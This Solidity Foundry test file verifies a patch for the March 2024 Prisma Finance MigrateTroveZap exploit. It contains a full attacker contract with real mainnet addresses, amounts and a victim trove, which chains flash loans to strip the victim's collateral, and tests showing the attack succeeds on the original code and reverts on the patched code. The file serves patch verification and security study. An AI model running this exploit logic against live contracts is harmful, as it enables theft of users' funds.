// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";

// Patch verification for the Prisma Finance MigrateTroveZap exploit (March 2024).
//
// The fix (patch/fix.diff): MigrateTroveZap.onFlashLoan() names its `initiator`
// argument and requires `initiator == address(this)`, so the close/open logic only runs
// for flash loans the Zap started itself (from migrateTrove()). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-Prisma_exp --match-path test/Prisma_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IDebtTokenLike {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
    function DEBT_GAS_COMPENSATION() external view returns (uint256);
}

interface IBorrowerOpsLike {
    function setDelegateApproval(address _delegate, bool _isApproved) external;
    function openTrove(
        address troveManager,
        address account,
        uint256 _maxFeePercentage,
        uint256 _collateralAmount,
        uint256 _debtAmount,
        address _upperHint,
        address _lowerHint
    ) external;
    function closeTrove(address troveManager, address account) external;
}

interface ITroveManagerLike {
    function getTroveCollAndDebt(address _borrower) external view returns (uint256 coll, uint256 debt);
}

interface IBalancerVaultLike {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

address constant WSTETH = 0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0;
address constant MKUSD = 0x4591DBfF62656E7859Afe5e45f6f47D3669fBB28;
address constant ZAP = 0xcC7218100da61441905e0c327749972e3CBee9EE;
address constant BORROWER_OPS = 0x72c590349535AD52e6953744cb2A36B409542719;
address constant TROVE_MANAGER = 0x1CC79f3F47BfC060b6F761FcD1afC6D399a968B6;
address constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant UPPER_HINT = 0xE87C6f39881D5bF51Cf46d3Dc7E1c1731C2f790A;
address constant LOWER_HINT = 0x89Ee26FCDFF6B109F81ABC6876600eC427F7907F;
address constant VICTIM = 0x56A201b872B50bBdEe0021ed4D1bb36359D291ED;
uint256 constant MAX_FEE = 5_000_000_325_833_471;

/// The DeFiHackLabs attack from test/Prisma_exp.sol (test_exploit + receiveFlashLoan),
/// moved into its own contract so it can run against both versions.
contract PrismaAttacker {
    function run() external {
        // Phase 1: flash-loan mkUSD straight to the Zap; data names the VICTIM's trove,
        // the same TroveManager on both sides and a much smaller collateral amount.
        uint256 amount = 1_442_100_643_475_620_087_665_721;
        uint256 coll = 463_184_447_350_099_685_758;
        bytes memory data = abi.encode(VICTIM, TROVE_MANAGER, TROVE_MANAGER, MAX_FEE, coll, UPPER_HINT, LOWER_HINT);
        IDebtTokenLike(MKUSD).flashLoan(ZAP, MKUSD, amount, data);

        // Phase 2: pull the wstETH stranded in the Zap out through the attacker's own trove.
        address[] memory tokens = new address[](1);
        tokens[0] = WSTETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1 ether;
        IBalancerVaultLike(BALANCER_VAULT).flashLoan(address(this), tokens, amounts, abi.encode(""));
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        IERC20Like(WSTETH).approve(BORROWER_OPS, type(uint256).max);
        IBorrowerOpsLike(BORROWER_OPS).setDelegateApproval(ZAP, true);
        IBorrowerOpsLike(BORROWER_OPS).openTrove(
            TROVE_MANAGER, address(this), MAX_FEE, 1 ether, 2_000 ether, UPPER_HINT, LOWER_HINT
        );

        uint256 coll = 1_282_797_208_306_130_557_587;
        bytes memory data =
            abi.encode(address(this), TROVE_MANAGER, TROVE_MANAGER, MAX_FEE, coll, UPPER_HINT, LOWER_HINT);
        IDebtTokenLike(MKUSD).flashLoan(ZAP, MKUSD, 2_000 ether, data);

        IBorrowerOpsLike(BORROWER_OPS).closeTrove(TROVE_MANAGER, address(this));
        IERC20Like(WSTETH).transfer(BALANCER_VAULT, 1 ether);
    }
}

contract PrismaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcc7218100da61441905e0c327749972e3cbee9ee.hex";
    uint256 constant SEED_MKUSD = 1_800_000_022_022_732_637; // the PoC's deal() for flash-loan fees

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_532_296);
        vm.label(ZAP, "MigrateTroveZap");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ZAP, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (PrismaAttacker attacker) {
        attacker = new PrismaAttacker();
        deal(MKUSD, address(attacker), SEED_MKUSD);
    }

    /// Control: on the original Zap the victim's trove is stripped and the attacker keeps the wstETH.
    function test_vulnerable_exploitStripsVictimCollateral() public {
        (uint256 collBefore,) = ITroveManagerLike(TROVE_MANAGER).getTroveCollAndDebt(VICTIM);
        PrismaAttacker attacker = _newAttacker();
        attacker.run();
        (uint256 collAfter,) = ITroveManagerLike(TROVE_MANAGER).getTroveCollAndDebt(VICTIM);
        uint256 profit = IERC20Like(WSTETH).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: victim coll before", collBefore, 18);
        emit log_named_decimal_uint("vulnerable: victim coll after", collAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker wstETH", profit, 18);
        assertEq(profit, 1_281_797_208_306_130_557_587, "attacker keeps the stripped collateral");
        assertLt(collAfter, collBefore, "victim trove stripped");
    }

    /// Same attack, patched Zap: the callback rejects the attacker-started loan, nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 collBefore, uint256 debtBefore) = ITroveManagerLike(TROVE_MANAGER).getTroveCollAndDebt(VICTIM);
        uint256 zapWstBefore = IERC20Like(WSTETH).balanceOf(ZAP);
        PrismaAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("!Initiator"));
        attacker.run();

        (uint256 collAfter, uint256 debtAfter) = ITroveManagerLike(TROVE_MANAGER).getTroveCollAndDebt(VICTIM);
        emit log_named_decimal_uint("patched: victim coll", collAfter, 18);
        emit log_named_decimal_uint("patched: victim debt", debtAfter, 18);
        emit log_named_decimal_uint("patched: attacker wstETH", IERC20Like(WSTETH).balanceOf(address(attacker)), 18);
        assertEq(collAfter, collBefore, "victim collateral untouched");
        assertEq(debtAfter, debtBefore, "victim debt untouched");
        assertEq(IERC20Like(WSTETH).balanceOf(address(attacker)), 0, "attacker got no wstETH");
        assertEq(IERC20Like(WSTETH).balanceOf(ZAP), zapWstBefore, "nothing stranded in the Zap");
        assertEq(IERC20Like(MKUSD).balanceOf(address(attacker)), SEED_MKUSD, "attacker keeps only its seed");
    }

    /// The patched callback still runs a loan the Zap itself starts, exactly as migrateTrove()
    /// encodes it (account = the caller, coll = that trove's own collateral). Only one wstETH
    /// TroveManager exists in the fork state, so the Zap's own flashLoan call is replayed with
    /// vm.prank(ZAP) and the same TroveManager on both sides; the trove is closed and reopened
    /// with the same collateral, and no collateral sticks to the Zap.
    function test_patched_zapInitiatedMigrationStillWorks() public {
        _applyPatch();
        address user = makeAddr("honestBorrower");
        deal(WSTETH, user, 10 ether);

        vm.startPrank(user);
        IERC20Like(WSTETH).approve(BORROWER_OPS, type(uint256).max);
        IBorrowerOpsLike(BORROWER_OPS).openTrove(TROVE_MANAGER, user, MAX_FEE, 10 ether, 5_000 ether, address(0), address(0));
        IBorrowerOpsLike(BORROWER_OPS).setDelegateApproval(ZAP, true);
        vm.stopPrank();

        (uint256 coll, uint256 debt) = ITroveManagerLike(TROVE_MANAGER).getTroveCollAndDebt(user);
        uint256 gasComp = IDebtTokenLike(MKUSD).DEBT_GAS_COMPENSATION();
        uint256 zapWstBefore = IERC20Like(WSTETH).balanceOf(ZAP);

        // what migrateTrove() does: debtToken.flashLoan(address(this), debtToken, debt - gasComp, abi.encode(msg.sender, ...))
        vm.prank(ZAP);
        IDebtTokenLike(MKUSD).flashLoan(
            ZAP, MKUSD, debt - gasComp, abi.encode(user, TROVE_MANAGER, TROVE_MANAGER, MAX_FEE, coll, address(0), address(0))
        );

        (uint256 collAfter, uint256 debtAfter) = ITroveManagerLike(TROVE_MANAGER).getTroveCollAndDebt(user);
        emit log_named_decimal_uint("patched: honest trove coll before/after", coll, 18);
        emit log_named_decimal_uint("patched: honest trove debt before", debt, 18);
        emit log_named_decimal_uint("patched: honest trove debt after", debtAfter, 18);
        assertEq(collAfter, coll, "trove reopened with the same collateral");
        assertGt(debtAfter, debt, "reopened debt covers the flash-loan and borrowing fees");
        assertEq(IERC20Like(WSTETH).balanceOf(ZAP), zapWstBefore, "no collateral sticks to the Zap");
        assertEq(IERC20Like(WSTETH).balanceOf(user), 0, "user's collateral stays in the trove");
    }
}
